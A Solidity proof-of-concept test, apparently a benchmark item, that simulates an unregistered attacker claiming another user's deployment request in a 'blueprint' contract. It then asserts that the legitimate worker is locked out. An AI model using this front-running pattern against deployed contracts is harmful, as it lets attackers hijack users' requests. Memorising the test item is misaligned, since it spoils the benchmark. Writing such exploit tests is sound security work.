// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L00_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant USER = address(0xCAFE);

    string internal constant SERVER = "https://example.com";
    string internal constant PROPOSAL_A = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ";
    string internal constant PROPOSAL_B = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo2fQ";

    function _createRequest(address user, bytes32 pid, string memory proposal)
        internal
        returns (bytes32 requestID)
    {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, SERVER);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Legitimate worker registers a public key.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"010203");

        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));

        bytes32 reqA = _createRequest(USER, pidA, PROPOSAL_A);
        bytes32 reqB = _createRequest(USER, pidB, PROPOSAL_B);

        // Before attack: legitimate worker can claim a fresh deployment request.
        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidA, reqA
        );
        vm.prank(WORKER);
        bool okBefore = _probe("workerClaim", address(blueprint), dataA);
        assertTrue(okBefore, "legitimate worker should claim before attack");

        // Attacker is not a registered worker but claims the fresh request B.
        vm.prank(ATTACKER);
        bool attacked = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(attacked, "attacker should be able to claim request");

        // After attack: legitimate worker cannot claim the fresh request B.
        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidB, reqB
        );
        vm.prank(WORKER);
        bool okAfter = _probe("workerClaim", address(blueprint), dataB);
        assertFalse(okAfter, "legitimate worker should be blocked after attacker claim");
    }
}
